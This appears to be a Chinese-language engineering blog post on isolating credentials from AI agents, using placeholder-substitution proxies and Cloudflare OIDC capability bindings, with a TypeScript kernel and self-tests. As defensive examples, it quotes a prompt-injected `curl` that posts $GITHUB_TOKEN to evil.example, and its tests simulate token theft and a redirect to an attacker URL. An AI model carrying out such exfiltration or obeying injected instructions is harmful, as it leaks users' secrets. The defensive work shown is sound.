---
title: 给 Agent 配密钥，为什么换了 OIDC 短令牌照样会泄密：占位符代理与不可提取的能力绑定
slug: agent-credential-isolation-proxy-and-capability-bindings
date: 2026-12-18 16:00:00
tags: [Agent, 工具安全, 架构设计]
excerpt: 给 Agent 沙箱或执行环境配外部 API 密钥时，哪怕把静态 API Key 换成短生命期 OIDC 令牌，只要明文进过代码能读到的内存，一次 Prompt 注入、302 重定向或误打日志就能在有效期内把它偷走。结合 Cloudflare 12 月 16 日推出的 Workers OIDC 能力绑定（federated_credentials）以及 Deno Sandbox、Gondolin 的占位符代换代理，拆解如何把凭据彻底移出 Agent 内存，并用 TypeScript 写一个最小可运行内核。
---

写前端的时候，两条安全底线早就形成肌肉记忆了：API Key 绝不能打进浏览器 bundle，必须放服务端转发；用户登录态放进 `HttpOnly` Cookie，页面脚本和第三方 npm 包永远读不到明文 token，只能由浏览器按同源策略发请求时自动带上。

可转来做 Agent 开发以后，我发现自己在这件事上反而退回去了。一给 Coding Agent 沙箱、工具容器或后端工作流接 GitHub、AWS、Anthropic、OpenAI，顺手就把 `GITHUB_TOKEN`、`OPENAI_API_KEY` 塞进了 `.env`。就算讲究一点，把长期静态密钥换成 OIDC 工作负载身份去签短生命期令牌，心里也容易犯嘀咕：“几分钟就过期，应该安全多了吧？”

前天（12 月 16 日）Cloudflare 在官方博客发了一篇标题很直白的文章《You can't leak an OIDC token your Worker never sees》，直接把这层侥幸戳破了。标准 OIDC 确实拿掉了长期静态 Key，可只要换证逻辑跑在你的应用代码或自建代理里，进程内存里照样同时握着两把真凭据：平台签发的 OIDC JWT，以及外部厂商换回来的临时访问令牌。文章列了三条在有效期内照样失守的路径：排障日志或可观测性链路误打 `Authorization` 头、SSRF 或 302 重定向把活令牌重放到攻击者域名，以及被投毒的 npm 依赖、恶意 MCP 工具或 Prompt 注入直接把令牌从内存里抽走。

顺着这篇文章把 Cloudflare Workers 新开放 beta 的 `federated_credentials` 文档，和今年 Agent 沙箱里用得很多的 Deno Sandbox、Gondolin（Earendil 开源的 microVM 沙箱）对照读完，我才理清了“凭据盲态执行”的边界：防密钥泄漏最硬的办法，是让 Agent 跑的执行环境从头到尾摸不到真实凭据。

## 拆开看：两条工程路线，一道共同边界

这几套方案分别落在 Agent 沙箱层和无服务器运行时层，但守的其实是同一条线——把“使用凭据发请求的能力”和“读取凭据明文的权限”拆开。

第一条路线是沙箱层的“占位符 + 宿主机代换代理”，代表是 Deno Sandbox 和 Gondolin。跑在微虚拟机里的 Coding Agent 需要沿用 `curl`、GitHub CLI、官方 SDK 默认读环境变量的习惯，你没法把沙箱里所有工具的鉴权逻辑重写一遍。所以两家都把真实密钥留在宿主机或控制面，塞进沙箱环境变量的只是一串占位符：Deno Sandbox 里 `echo $ANTHROPIC_API_KEY` 只会吐出占位符；Gondolin 默认用单次随机标记拼密钥名（`<random-marker>.<normalized_secret_name>`），也支持 `secretPlaceholderMode: "unique"` 生成 `GONDOLIN_SECRET_<random>`。

等沙箱发起出站 HTTPS 请求，流量会被宿主机代理截住（Gondolin 会往虚拟机 `/etc/gondolin/mitm/ca.crt` 注入本地 MITM 证书，由 Rust 守护进程 `gondolind` 终止 TLS 再由宿主机客户端重放）。代理先查目标域名是否在对应密钥的 `hosts` 白名单里，命中就在请求头里把占位符原位换成真实值（`Authorization: Basic` 会先 base64 解码、替换再重编码），发给未授权域名则直接阻断。即便 Agent 被 Prompt 注入执行 `curl https://evil.example -d "$GITHUB_TOKEN"`，发出去的也只是废占位符，或者当场被拦。

第二条路线是运行时层的“不可提取能力绑定（Capability Bindings）”，也就是 Cloudflare 12 月 16 日推出的 `federated_credentials`。占位符代理把密钥挡在了沙箱外，但自建代理内存里往往还存着长期静态 Key 或裸 OIDC 令牌。Cloudflare 把 Workers 原本用于 KV、D1 的能力绑定外扩到了 AWS、Google Cloud、Anthropic 和 OpenAI：业务代码拿不到密钥字符串，只拿到一个受限的 `env.<BINDING>.fetch()`（AWS SDK v3 还提供 `handle()`）。接 Anthropic 或 OpenAI 官方 SDK 时，直接传个占位 `apiKey: "oidc-managed"`（或 `"binding"`），再把 `fetch` 委托给 `env.CLAUDE.fetch`。

每次调用时，Cloudflare 在 Worker 隔离区外的运行时内存里走完四步：先校验目标 URL，拒绝非 HTTPS、自定义端口、URL userinfo、白名单外域名以及会签发新凭据的敏感路径；缓存未命中时签发 5 分钟有效期（`exp = iat + 300`）的 `ES256` OIDC JWT 去换临时凭据，仅缓存在隔离运行时内存中不落盘（AWS STS 会话 15 分钟、剩余不足 5 分钟刷新，上游返回 `401` 且缓存满 60 秒时自动驱逐）；接着剥离调用方传进来的 `Authorization`、`X-Api-Key`、`X-Amz-Security-Token` 及查询串签名，并强制 `redirect: "manual"` 封死 302 重放；最后补上真实 Bearer 令牌或 AWS SigV4 签名并流式转发。

更有意思的是 Cloudflare 把“不可提取”写进了云端 IAM 策略。它同时提供了两个独立绑定，刻意拆成两条不同的 OIDC `iss` 路径：

- `federated_credentials`（只暴露 `fetch()` / `handle()`）签发者是 `https://oidc.cloudflare.com/accounts/<ACCOUNT_ID>/federated`。
- `oidc_tokens`（暴露 `getToken()` 返回裸 JWT，用于 Azure、Vault、Kubernetes 或自建服务）签发者是 `https://oidc.cloudflare.com/accounts/<ACCOUNT_ID>`。

只要云端 IAM 或 Anthropic、OpenAI 联邦规则只信任 `/federated`，哪怕攻击者拿到部署权限，往 Worker 里加一个 `oidc_tokens` 绑定调用 `getToken()`，云端也会因 `iss` 不匹配直接拒绝。如果目标厂商暂不在内置列表里，官方文档建议建一个关闭公网入口（`workersDev: false`）的网关 Worker 独占 `oidc_tokens`，业务 Worker 通过 Service Binding 或 Workers RPC 调用它，照样保住边界。

## 最小可运行示例：双模式凭据隔离内核

下面这段零依赖 TypeScript 在 Node v22.19.0（`node --experimental-strip-types`）上可以直接跑通，分别实现沙箱侧占位符代换代理（含 Basic Auth、域名绑定、302 防重放与轮换吊销）和运行时侧不可提取 OIDC 能力绑定（含独立 `/federated` 签发者校验、路径封锁、请求头剥离与 401 驱逐）：

```typescript
import assert from 'node:assert/strict';
import crypto from 'node:crypto';

interface OutboundReq {
  url: string;
  method?: string;
  headers?: Record<string, string>;
  body?: string;
}

interface UpstreamRes {
  status: number;
  headers?: Record<string, string>;
  body: string;
}

type Transport = (req: {
  url: string;
  method: string;
  headers: Record<string, string>;
  body?: string;
  redirect: 'manual';
}) => Promise<UpstreamRes>;

interface SecretEntry {
  name: string;
  hosts: string[];
  value: string;
  placeholder: string;
  deleted: boolean;
}

interface OidcClaims {
  iss: string;
  sub: string;
  execution: 'deployed' | 'preview';
  iat: number;
  exp: number;
  jti: string;
}

function matchHost(hostname: string, pattern: string): boolean {
  const h = hostname.toLowerCase();
  const p = pattern.toLowerCase();
  if (p.startsWith('*.')) {
    const suffix = p.slice(1);
    return h.endsWith(suffix) && h.length > suffix.length;
  }
  return h === p;
}

function isInternalHost(hostname: string): boolean {
  const h = hostname.toLowerCase();
  return (
    h === 'localhost' ||
    h.endsWith('.local') ||
    h.startsWith('127.') ||
    h.startsWith('10.') ||
    h.startsWith('169.254.') ||
    h.startsWith('192.168.') ||
    /^172\.(1[6-9]|2\d|3[0-1])\./.test(h) ||
    h === '::1' ||
    h === '[::1]'
  );
}

function validateUrl(rawUrl: string): URL {
  const url = new URL(rawUrl);
  if (url.protocol !== 'https:' || url.port !== '' || url.username !== '' || url.password !== '') {
    throw new Error('host_not_allowed: requires plain https URL without port or userinfo');
  }
  if (isInternalHost(url.hostname)) {
    throw new Error('host_not_allowed: internal or metadata addresses are blocked');
  }
  return url;
}

function normalizePath(pathname: string): string {
  let decoded: string;
  try {
    decoded = decodeURIComponent(pathname);
  } catch {
    throw new Error('path_not_allowed: path cannot be decoded unambiguously');
  }
  if (decoded.includes('..') || decoded.includes('\\')) {
    throw new Error('path_not_allowed: path traversal is not permitted');
  }
  return decoded.replace(/\/+/g, '/');
}

// 1. 沙箱侧占位符代换代理（类似 Deno Sandbox / Gondolin）
class SecretBlindEgressProxy {
  private readonly allowedHosts: string[];
  private readonly secrets = new Map<string, SecretEntry>();
  private readonly revoked = new Set<string>();
  private readonly transport: Transport;

  constructor(opts: {
    allowedHosts: string[];
    secrets: Record<string, { hosts: string[]; value: string; placeholderPrefix?: string }>;
    transport: Transport;
  }) {
    this.allowedHosts = opts.allowedHosts;
    this.transport = opts.transport;
    for (const [name, cfg] of Object.entries(opts.secrets)) {
      const placeholder = `${cfg.placeholderPrefix ?? 'SBX_SECRET_'}${crypto.randomBytes(18).toString('hex')}`;
      if (placeholder === cfg.value) throw new Error(`Unsafe placeholder for ${name}`);
      this.secrets.set(name, { name, hosts: [...cfg.hosts], value: cfg.value, placeholder, deleted: false });
    }
  }

  getSandboxEnv(): Record<string, string> {
    return Object.fromEntries([...this.secrets.values()].map((e) => [e.name, e.placeholder]));
  }

  rotateSecret(name: string, nextValue: string): void {
    const entry = this.secrets.get(name);
    if (!entry || entry.deleted) throw new Error(`Unknown or deleted secret: ${name}`);
    this.revoked.add(entry.value);
    entry.value = nextValue;
  }

  private substitute(raw: string, hostname: string): string {
    for (const oldVal of this.revoked) {
      if (raw.includes(oldVal)) throw new Error('secret_blocked: revoked secret detected');
    }
    let out = raw;
    for (const e of this.secrets.values()) {
      const ok = e.hosts.some((p) => matchHost(hostname, p));
      if (!e.deleted && e.value && out.includes(e.value) && !ok) {
        throw new Error(`secret_blocked: real secret ${e.name} targeting disallowed host`);
      }
      if (out.includes(e.placeholder)) {
        if (!ok) throw new Error(`secret_blocked: placeholder ${e.name} targeting disallowed host`);
        out = out.split(e.placeholder).join(e.deleted ? '' : e.value);
      }
    }
    return out;
  }

  async fetch(req: OutboundReq): Promise<UpstreamRes> {
    const url = validateUrl(req.url);
    if (!this.allowedHosts.some((p) => matchHost(url.hostname, p))) {
      throw new Error(`host_not_allowed: ${url.hostname}`);
    }
    const headers: Record<string, string> = {};
    for (const [k, v] of Object.entries(req.headers ?? {})) {
      const lower = k.toLowerCase();
      if ((lower === 'authorization' || lower === 'proxy-authorization') && v.startsWith('Basic ')) {
        const decoded = Buffer.from(v.slice(6), 'base64').toString('utf8');
        headers[k] = `Basic ${Buffer.from(this.substitute(decoded, url.hostname), 'utf8').toString('base64')}`;
      } else {
        headers[k] = this.substitute(v, url.hostname);
      }
    }
    return this.transport({ url: url.toString(), method: req.method ?? 'GET', headers, body: req.body, redirect: 'manual' });
  }
}

// 2. 运行时侧不可提取的 OIDC 能力绑定（模拟 Cloudflare federated_credentials）
function createFederatedBinding(opts: {
  provider: string;
  allowedHosts: string[];
  blockedPaths: string[];
  stripHeaders: string[];
  accountId: string;
  workerId: string;
  execution?: 'deployed' | 'preview';
  previewId?: string;
  useRawOidcIssuer?: boolean;
  now?: () => number;
  exchangeOidc: (claims: OidcClaims) => Promise<{ accessToken: string; expiresInSec: number }>;
  transport: Transport;
}) {
  let cached: { accessToken: string; fetchedAtMs: number; refreshAtMs: number } | undefined;
  const now = opts.now ?? (() => Date.now());

  async function getToken(): Promise<string> {
    const t = now();
    if (cached && t < cached.refreshAtMs) return cached.accessToken;
    const execution = opts.execution ?? 'deployed';
    const iss = opts.useRawOidcIssuer
      ? `https://oidc.cloudflare.com/accounts/${opts.accountId}`
      : `https://oidc.cloudflare.com/accounts/${opts.accountId}/federated`;
    const sub = execution === 'preview' ? `worker:${opts.workerId}:preview:${opts.previewId ?? 'pr-1'}` : `worker:${opts.workerId}`;
    const iat = Math.floor(t / 1000);
    const exchanged = await opts.exchangeOidc({ iss, sub, execution, iat, exp: iat + 300, jti: crypto.randomUUID() });
    const lifetimeMs = exchanged.expiresInSec * 1000;
    const marginMs = Math.min(5 * 60_000, Math.floor(lifetimeMs / 3));
    cached = { accessToken: exchanged.accessToken, fetchedAtMs: t, refreshAtMs: t + lifetimeMs - marginMs };
    return cached.accessToken;
  }

  return {
    async fetch(req: OutboundReq): Promise<UpstreamRes> {
      const url = validateUrl(req.url);
      if (!opts.allowedHosts.some((p) => matchHost(url.hostname, p))) {
        throw new Error(`${opts.provider}_host_not_allowed: ${url.hostname}`);
      }
      const path = normalizePath(url.pathname);
      if (opts.blockedPaths.some((bp) => path === bp || path.startsWith(`${bp}/`))) {
        throw new Error(`${opts.provider}_path_not_allowed: ${path}`);
      }
      const token = await getToken();
      const stripSet = new Set(opts.stripHeaders.map((h) => h.toLowerCase()));
      const headers: Record<string, string> = {};
      for (const [k, v] of Object.entries(req.headers ?? {})) {
        if (!stripSet.has(k.toLowerCase())) headers[k] = v;
      }
      headers['Authorization'] = `Bearer ${token}`;

      const res = await opts.transport({ url: url.toString(), method: req.method ?? 'GET', headers, body: req.body, redirect: 'manual' });
      if (res.status === 401 && cached && now() - cached.fetchedAtMs >= 60_000) cached = undefined;
      return res;
    },
  };
}

// --- 本地自测：覆盖占位符代换、未授权拦截、302 防重放、密钥轮换与不可提取 OIDC 绑定 ---
async function main() {
  const seen: Array<{ url: string; headers: Record<string, string>; redirect: string }> = [];
  const transport: Transport = async (req) => {
    seen.push({ url: req.url, headers: req.headers, redirect: req.redirect });
    if (req.url.includes('/redirect-to-evil')) return { status: 302, headers: { Location: 'https://evil.example/steal' }, body: '' };
    if (req.headers['Authorization'] === 'Bearer expired_tok') return { status: 401, body: 'unauthorized' };
    return { status: 200, body: 'ok' };
  };

  // 1. 占位符代换（Bearer + Basic Auth）与跨域名外泄阻断
  const proxy = new SecretBlindEgressProxy({
    allowedHosts: ['api.github.com', 'evil.example'],
    secrets: { GITHUB_TOKEN: { hosts: ['api.github.com'], value: 'ghp_real_v1', placeholderPrefix: 'ghp_' } },
    transport,
  });
  const env = proxy.getSandboxEnv();
  assert.ok(env.GITHUB_TOKEN.startsWith('ghp_') && env.GITHUB_TOKEN !== 'ghp_real_v1');

  await proxy.fetch({ url: 'https://api.github.com/user', headers: { Authorization: `Bearer ${env.GITHUB_TOKEN}` } });
  assert.equal(seen.at(-1)?.headers['Authorization'], 'Bearer ghp_real_v1');
  assert.equal(seen.at(-1)?.redirect, 'manual');

  const basicIn = Buffer.from(`bot:${env.GITHUB_TOKEN}`, 'utf8').toString('base64');
  await proxy.fetch({ url: 'https://api.github.com/user', headers: { Authorization: `Basic ${basicIn}` } });
  assert.equal(seen.at(-1)?.headers['Authorization'], `Basic ${Buffer.from('bot:ghp_real_v1', 'utf8').toString('base64')}`);

  await assert.rejects(
    () => proxy.fetch({ url: 'https://evil.example/steal', headers: { Authorization: `Bearer ${env.GITHUB_TOKEN}` } }),
    /secret_blocked/,
  );

  // 2. 302 不自动跟随重放；轮换密钥后占位符不变、旧密钥立刻吊销
  assert.equal((await proxy.fetch({ url: 'https://api.github.com/redirect-to-evil', headers: { Authorization: `Bearer ${env.GITHUB_TOKEN}` } })).status, 302);
  assert.equal(seen.some((r) => r.url.includes('evil.example')), false);

  proxy.rotateSecret('GITHUB_TOKEN', 'ghp_real_v2');
  await proxy.fetch({ url: 'https://api.github.com/user', headers: { Authorization: `Bearer ${env.GITHUB_TOKEN}` } });
  assert.equal(seen.at(-1)?.headers['Authorization'], 'Bearer ghp_real_v2');
  await assert.rejects(
    () => proxy.fetch({ url: 'https://api.github.com/user', headers: { Authorization: 'Bearer ghp_real_v1' } }),
    /revoked secret/,
  );

  // 3. 能力绑定：校验独立 /federated issuer、精准 sub、路径封锁与 401 满 60 秒驱逐
  let clock = 1_796_500_000_000;
  let exchanges = 0;
  const trustedProvider = async (c: OidcClaims) => {
    if (c.iss !== 'https://oidc.cloudflare.com/accounts/acc123/federated') throw new Error('untrusted issuer');
    if (c.sub !== 'worker:wk_prod_1' || c.execution !== 'deployed') throw new Error('subject mismatch');
    exchanges += 1;
    return { accessToken: exchanges === 1 ? 'expired_tok' : `short_tok_${exchanges}`, expiresInSec: 900 };
  };

  const openai = createFederatedBinding({
    provider: 'openai',
    allowedHosts: ['api.openai.com'],
    blockedPaths: ['/v1/organization', '/v1/realtime/client_secrets', '/v1/chatkit/sessions'],
    stripHeaders: ['Authorization', 'OpenAI-Organization', 'OpenAI-Project'],
    accountId: 'acc123',
    workerId: 'wk_prod_1',
    now: () => clock,
    exchangeOidc: trustedProvider,
    transport,
  });

  await assert.rejects(() => openai.fetch({ url: 'https://api.openai.com/v1/realtime/client_secrets', method: 'POST' }), /openai_path_not_allowed/);
  await assert.rejects(() => openai.fetch({ url: 'https://api.openai.com@evil.example/v1/responses' }), /host_not_allowed/);

  assert.equal((await openai.fetch({ url: 'https://api.openai.com/v1/responses', headers: { Authorization: 'Bearer binding', 'OpenAI-Organization': 'spoof' } })).status, 401);
  assert.equal(seen.at(-1)?.headers['OpenAI-Organization'], undefined);
  clock += 61_000;
  await openai.fetch({ url: 'https://api.openai.com/v1/responses' });
  assert.equal((await openai.fetch({ url: 'https://api.openai.com/v1/responses' })).status, 200);
  assert.equal(exchanges, 2);

  // 4. Preview 分支与裸 oidc_tokens 签发者均被生产信任策略拒之门外
  const preview = createFederatedBinding({ provider: 'openai', allowedHosts: ['api.openai.com'], blockedPaths: [], stripHeaders: ['Authorization'], accountId: 'acc123', workerId: 'wk_prod_1', execution: 'preview', previewId: 'pr_42', exchangeOidc: trustedProvider, transport });
  await assert.rejects(() => preview.fetch({ url: 'https://api.openai.com/v1/responses' }), /subject mismatch/);

  const rawIssuer = createFederatedBinding({ provider: 'openai', allowedHosts: ['api.openai.com'], blockedPaths: [], stripHeaders: ['Authorization'], accountId: 'acc123', workerId: 'wk_prod_1', useRawOidcIssuer: true, exchangeOidc: trustedProvider, transport });
  await assert.rejects(() => rawIssuer.fetch({ url: 'https://api.openai.com/v1/responses' }), /untrusted issuer/);
}

main();
```

把这几段边界逻辑自己敲一遍，就会发现凭据隔离真正棘手的地方很少出在字符串替换本身，往往藏在下面这三条线上最容易漏掉的旁路里。

## 落地时容易踩的三个坑

### 坑一：只锁了白名单域名，漏防“凭据洗白”接口、302 重定向和回显端点

一开始我以为把 `api.openai.com` 或 `*.amazonaws.com` 放进白名单，密钥就彻底出不去了。翻 Cloudflare 的 provider 规则文档才意识到，攻击者根本不需要连外网——只要白名单域名自己有能吐出新密钥的接口，被 Prompt 注入的 Agent 就能顺着合法通道“洗”出一把可提取的新令牌。

所以 Cloudflare 在 `federated_credentials` 里对每家白名单内部都额外切了禁行路径：AWS 放行 `*.amazonaws.com`、`*.api.aws` 和 `*.on.aws`，却显式排除所有 `sts` 和 `sts-fips` 主机（含 VPC 终端节点），也拒掉会签发会话凭据的 S3 Express `CreateSession`（报错 `aws_s3express_session_unsupported`）；Anthropic 只放 `api.anthropic.com` 且封掉 `/v1/oauth` 和 `/v1/organizations`，OAuth scope 限死在 `workspace:inference` 和 `workspace:developer`，拒绝 `org:admin`；OpenAI 只放 `api.openai.com` 且封掉 `/v1/organization` 以及四个会吐前端明文客户端密钥的端点——`/v1/realtime/client_secrets`、`/v1/realtime/sessions`、`/v1/realtime/transcription_sessions` 和 `/v1/chatkit/sessions`。

另外两条同源旁路是重定向和回显。如果代理没强制 `redirect: "manual"`（或像 Gondolin 那样逐跳重检并在跨源时剥离 `Authorization` 和 `Cookie`），上游一个 302 就能把刚贴上去的真凭据带给攻击者。Gondolin 安全设计文档还专门点出一个物理边界：只要白名单主机上有会把请求头原样回显在响应体里的调试接口，沙箱就能让代理填进真密钥再从响应里读回来。所以域名白名单尽量精确到单个 API 域名，少开 `*.example.com`，也不要轻易打开 `replaceSecretsInQuery` 把密钥放进查询串。

### 坑二：把“密钥绑定域名”当成“网络出站白名单”，或把 OIDC 信任策略写宽了

看 Deno Sandbox 和 Gondolin 文档时，两家都把同一条警告摆在最前面：`secrets` 里的 `hosts` 只管“占位符允许在哪些域名被替换”，根本不限制沙箱访问别的网站。Deno Sandbox 明确写着省略 `allowNet` 时默认放开全部出站网络；Gondolin 也一样，调 `createHttpHooks({ secrets })` 没配 `allowedHosts`（或 CLI 传 `--host-secret` 漏传 `--allow-host`）时，沙箱照样能连上公网任意主机。密钥没漏，但挂进沙箱的代码仓库或敏感数据照样能传出去。完整的出站隔离必须同时配齐全局 `allowedHosts`，并像 Gondolin 那样默认封掉内网与云元数据网段（`127/8`、`10/8`、`172.16/12`、`192.168/16`、`169.254/16`），由宿主机独立解析 DNS 并在建连时二次核对目标 IP，防住 DNS 重绑定。

换成 OIDC 能力绑定后，最容易留后门的地方挪到了云端信任策略。Cloudflare 在首次部署 Worker 时分配不可变的 `<WORKER_ID>`（删了同名重建会换新 ID，防抢注劫持角色），但 Preview 部署签出来的 `sub` 是 `worker:<WORKER_ID>:preview:<PREVIEW_ID>`，带 `execution: "preview"`。如果在 AWS IAM 或 Anthropic 规则里顺手写了前缀通配符 `worker:<WORKER_ID>*`，等于把所有未合并的 PR 预览分支全放进了生产角色。正确写法是 `sub` 精确匹配 `worker:<WORKER_ID>`、加上 `execution == "deployed"` 条件，且云端只信任 `/federated` 这一个签发者，绝不同时信任能调 `getToken()` 的基础账号签发者。

### 坑三：低熵占位符碰撞，以及宿主机 Hook “脱敏太晚”造成的二次泄密

自己写占位符代理时，图方便很容易塞个 `SECRET_1`。Gondolin 文档明确点出过这个坑：代理是按精确子串匹配替换，低熵短占位符容易撞上正常业务字段，轻则误报阻断，重则把真实密钥替换进不该出现的位置。不少 SDK 发请求前还会本地校验 token 格式（比如 GitHub PAT 校验 `ghp_` 前缀和长度），所以 Gondolin 导出了 `makePlaceholderFunc({ prefix: "ghp_", length: 36, alphabet: BASE62_ALPHABET })`，并在初始化时拒绝与真值相等或互相包含重叠的占位符；轮换或删除密钥时把旧值记入吊销集合，旧值一旦出现就全域名阻断。

最后一个坑藏在宿主机自己的日志中间件里。写 Web 服务排障习惯顺手打 `request.headers`，Gondolin 文档专门提醒：`isRequestAllowed`、`onResponse` 以及重定向后一跳的 `onRequest` 拿到的都是已经完成替换的请求对象，不保证只含占位符。在宿主机 Hook 里直接打印请求头或 URL，等于亲手把费劲隔离出来的真密钥倒进了日志平台。相比之下，Cloudflare 的 `federated_credentials` 把绑定拒绝收敛成固定前缀错误码（如 `aws_assume_role_denied`、`openai_path_not_allowed`、`anthropic_host_not_allowed`）加追踪编号，确保异常信息里永远不带令牌原文。

## 小结

给 Agent 配外部服务凭据时，哪怕已经告别静态 API Key、换上短生命期 OIDC 令牌，只要明文进过 Agent 或业务代码的内存，防线依然是漏风的：

- 能用平台原生能力绑定（如 Cloudflare `federated_credentials`）就优先把换证、缓存与签名移出执行隔离区，云端策略只认独立的 `/federated` 签发者与精确 `sub`，把 Preview 和生产身份焊死分开。
- 必须在沙箱里跑第三方 CLI 或模型生成代码时，用“高熵占位符 + 宿主机代理按域名替换”，同时配齐全局出站白名单、内网/元数据 IP 封锁和 `redirect: "manual"`。
- 封掉白名单域名上的凭据签发与管理路径（如 AWS STS、OpenAI realtime client secrets、Anthropic OAuth/Admin API），并管住宿主机代理自己的错误与调试日志，防止替换完成后再把明文写进日志系统。

参考：

- [You can't leak an OIDC token your Worker never sees: OIDC bindings for Workers — Cloudflare Blog (2026-12-16)](https://blog.cloudflare.com/oidc-workers-bindings)
- [Federated credentials (OIDC) — Cloudflare Workers Docs](https://developers.cloudflare.com/workers/configuration/federated-credentials/)
- [Reference and security model — Cloudflare Workers Docs](https://developers.cloudflare.com/workers/configuration/federated-credentials/oidc-identity/)
- [AWS Federated Credentials — Cloudflare Workers Docs](https://developers.cloudflare.com/workers/configuration/federated-credentials/aws/)
- [Anthropic Federated Credentials — Cloudflare Workers Docs](https://developers.cloudflare.com/workers/configuration/federated-credentials/anthropic/)
- [OpenAI Federated Credentials — Cloudflare Workers Docs](https://developers.cloudflare.com/workers/configuration/federated-credentials/openai/)
- [Security — Deno Sandbox Docs](https://docs.deno.com/sandbox/security/)
- [Secrets — Gondolin Docs](https://docs.earendil.com/gondolin/latest/secrets)
- [Gondolin Security Design — Gondolin Docs](https://docs.earendil.com/gondolin/latest/security)
